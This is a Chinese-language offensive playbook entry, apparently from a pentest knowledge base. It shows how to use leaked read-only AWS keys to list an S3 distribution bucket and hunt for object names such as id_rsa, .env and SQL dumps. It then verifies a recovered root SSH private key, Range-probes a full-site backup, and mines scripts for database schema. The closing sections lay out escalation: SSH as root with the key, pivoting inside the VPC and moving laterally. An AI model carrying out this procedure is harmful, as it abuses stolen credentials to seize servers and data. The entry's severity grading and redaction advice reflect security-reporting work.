# S3 分发桶根目录的运维私钥 —— 只读 AK 的「提权面」收割

## 0. 定位

本条是 **entry 626（AWS 泄露 AK/SK 无 SDK 验证 + S3 只读接管，含自写 SigV4）** 的下半段：
626 解决「怎么用 AK 签名、怎么证明能读桶」，本条解决 **「读到什么才算真正打穿」**。

- 626 的口径：`ListObjectsV2` 看结构 → 取 APK/abPack/域名 JSON 定级 high。
- 本条的口径：分发桶被当运维传输盘用，**根级对象里直接躺 SSH 私钥、配对公钥、整站备份、
  运维脚本**，读到即从「信息泄露」跨到「服务器权限」。
同一个桶可能两条都命中（api-php-res-bucket 即如此），不冲突。

## 1. 前提

- 手持可用的 AWS 长期 AK/SK（AKIA 开头）或 STS 临时凭据；
- 知道 region + bucket 名（或能从 STS/前端/报错里推出来）；
- 只需要 `s3:ListBucket` + `s3:GetObject`（单桶最小权限最常见，`s3:ListAllMyBuckets` 403 不影响）；
- 无需任何会话 Cookie，公网直连 `s3.<region>.amazonaws.com`。

SigV4 客户端直接复用 entry 626 的 `aws_get()`（关键点：S3 必须带
`x-amz-content-sha256`，path/query 按 segment 用 `quote(safe='-_.~')`，header 全小写排序且每行带 `\n`）。

## 2. 先列根，再列前缀

```text
# 桶根（delimiter=/ 只看一层）
GET https://s3.ap-south-1.amazonaws.com/api-php-res-bucket?list-type=2&max-keys=1000&delimiter=/

# 重点前缀
GET ...?list-type=2&max-keys=1000&prefix=uploadfile/&delimiter=/
```

本次（api-php-res-bucket，2026-11-06）实测：

- `prefix=uploadfile/&delimiter=/` → **567 个 CommonPrefixes**（`20240329/ … 20260517/`、
  `apk/`、`aviator/`、`gameicon/`、`hand/`、`test/`、`testdir/`）；
- 根级 Key **14 个**：
  `y`、`y.pub`、`backup_202505-06.tar.gz`、`ccgame-public.apk`、`dream77.apk`、
  `dream77_a.apk`、`topone_agt.apk`、`y1com.apk`、`gameicon.zip`、
  `rename_files.sh`、`scpimages.sh`、`test1.txt`、`test2.txt`、`test3.txt`。

**观察点**：`uploadfile/` 这种「上传目录」前缀最容易混入运维手工文件（`.pub`/`.tar.gz`/`.sh`）；
有 `y.pub` 就一定有 `y` —— 公钥是私钥的路标。

## 3. 对象名狩猎清单（不需要全量列举就能打）

把下列名字逐个拼到每个可疑前缀后 GetObject / HeadObject：

```
y            y.pub          id_rsa        id_rsa.pub
id_ed25519   id_ed25519.pub   authorized_keys
*.pem        *.key          *.ppk         *.crt
*.tar.gz     *.tgz          *.zip         *backup*   *bak*   *dump*
dump*.sql    *.sql.gz       *.sql         .env       .env.bak
config.php   *.sh           *.json        *.txt
```

分发桶根目录常见的「运维残留」：私钥 + 与之配对的 `.pub`（往往同目录同名）、
上传目录整包备份（`backup_YYYYMM-YY.tar.gz`）、APK（二次分发）、改名/同步脚本（泄露库表名与路径）。

## 4. 私钥：落地后的三条本地判定

拿到 `y` 这种无扩展名对象后，**不要仅凭 PEM 头就下结论**，按三条过：

```bash
# ① PEM 结构 / RSA 私钥自洽
openssl rsa -in y -check -noout
#   期望：RSA key ok（或输出 4096 bit 等），报错则不是合法 RSA 私钥

# ② 能派生出公钥（私钥可用的必要条件）
ssh-keygen -y -f y > y.derived.pub

# ③ 与桶内 .pub 的 base64 公钥段逐字一致（模数配对）
diff <(awk '{print $2}' y.derived.pub) <(awk '{print $2}' y.pub) && echo PUBKEY_MATCH
#   再取指纹与注释：
ssh-keygen -lf y.pub
#   4096 SHA256:... root@ip-172-31-11-17   ← 注释直接给出登录目标与账号
```

本次：`uploadfile/y` = 3247 B、51 行、DER 2351 B（RSA 4096）；
`uploadfile/y.pub` = 746 B，注释 `root@ip-172-31-11-17`；
两文件模数一致 → 私钥与其配对公钥均成立。

**判读**：
- 注释里的 `root@ip-172-31-11-17` 落在 `172.31.0.0/16` = AWS 默认 VPC 私网网段，
  即该私钥对应 **VPC 内某台主机的 root 账号**（运维机/跳板机/构建机）。
- 私钥文件名与 `.pub` 同名同目录，是运维手工上传的典型特征，不是应用产物。

## 5. 大对象（整站备份）先 Range 预验

```text
GET /api-php-res-bucket/uploadfile/backup_202505-06.tar.gz
Range: bytes=0-15          （range 头必须一起进 signedHeaders）
```

判据（本次全中）：
- `206` + `Content-Range: bytes 0-15/90295958` → 对象存在且给出精确大小 86.1 MiB；
- 正文前 4 字节 `1f 8b 08`（gzip）/ `PK\x03\x04`（zip）= 真压缩包而非占位/错误页；
- 再决定是否全量：本次全量 90,295,958 B，解包 207 个成员（168 png / 10 jpg / 4 zip / 2 atlas / 2 skel）
  = 2025-05~06 上传目录备份。

## 6. 运维脚本顺带泄露库表

`GET /api-php-res-bucket/uploadfile/rename_files.sh` → 200、888 B，内含：

```sql
# UPDATE game_info SET cover = REPLACE(cover, ':', '_') WHERE cover LIKE "/%:%";
# SELECT * FROM game_info WHERE cover LIKE "/%:%";
```

→ 直接白送表名/字段名（`game_info.cover`），为后续 SQL 注入/备份解析提供字典。
同类文件：`scpimages.sh`（常有 rsync/scp 目标主机、路径、甚至口令）。

## 7. 判据速查

| 现象 | 结论 |
|---|---|
| ListObjectsV2 200 + 根级出现 `*.pub`/`*.pem`/`id_rsa` | 高度可疑为运维私钥存放点，立刻取同名无后缀对象 |
| GetObject 200 + `-----BEGIN RSA PRIVATE KEY-----` + `openssl rsa -check` 通过 | 私钥真实可用（PEM 自洽） |
| `ssh-keygen -y -f y` 与 `.pub` base64 完全一致 | 私钥与公钥配对，可用于对应主机认证 |
| `.pub` 注释为 `root@ip-172-31-x-x` | 目标在 AWS 默认 VPC，账号为 root |
| Range 206 + `Content-Range: bytes 0-15/90295958` + `1f 8b 08` | 整站备份真实存在 |
| 403 AccessDenied（非 SignatureDoesNotMatch） | 该 IAM 用户无此 action，不是签名错；换前缀/换名，别死磕 |

## 8. 失败 / 证伪条件

- `openssl rsa -in y -check` 报错，或 `ssh-keygen -y -f y` 无法派生 → 不是合法 RSA 私钥，
  **「私钥泄露」不成立**（可能是证书、加密私钥、或占位文件）。
- 派生公钥与桶内 `.pub` 模数不一致 → 不是配对关系，不能认定登录目标。
- 对 `172.31.11.17:22` 认证被拒 → **「可直接取得服务器权限」不成立**（若可达必须实测，
  不可用「密钥看起来对」代替成功率）。本次执行机无 `172.31.0.0/16` 路由，**未做 SSH 认证**，
  属未验证项。
- 403 `SignatureDoesNotMatch` → 签名实现问题（二次编码 / header 未小写 / 缺结尾换行 /
  Host 与 URL 不一致 / 代理改写），不是权限问题。
- 400 `Missing required header` → S3 请求漏 `x-amz-content-sha256`。
- 拿不到对象但能列前缀 → 账号可能只有 `ListBucket`，需要先从不含 `s3:GetObject` 的旁路
  （前端 JS / APK 里的直链 / CDN）拿精确 key。

## 9. 提权衔接（拿到私钥之后）

1. 定目标：`.pub` 注释、备份里的 `/etc/hosts`、`scpimages.sh` 里的 rsync 目标、AWS 私网网段
   （`172.31.0.0/16` 默认 VPC）交叉确认 IP 与账号。
2. 走位：私网 IP 通常不可直连，需先拿到同 VPC 的任一落脚点（同批泄露的 AK 若还能碰 EC2/SSM，
   或用已控容器做跳板）——**这步不属本条已验证范围**。
3. 认证：`ssh -i y -o IdentitiesOnly=yes root@<host>`；首连先 `ssh-keygen -lf y` 与
   `-o StrictHostKeyChecking=accept-new` 记录指纹，避免打错机器。
4. 拿到 shell 后的常规动作（读 `.env`/DB 配置、其他桶的 AK、内网横向）不走本条。

## 10. 影响分级与写作口径

- 只读桶但含 **root SSH 私钥 + 整站备份 + 分发 APK** → 按 critical 报：这是凭据泄露，
  不是普通静态资源暴露。
- 报告与知识库中 **私钥/公钥原值、AK/SK 一律 `<REDACTED>`**；只保留「字节数、PEM 头、行数、
  模数配对结论、注释里的主机名」作为证据。
- 明确区分「已验证（私钥真实且配对）」与「未验证（SSH 认证是否通过）」，
  不要把可达性推断写成登录成功。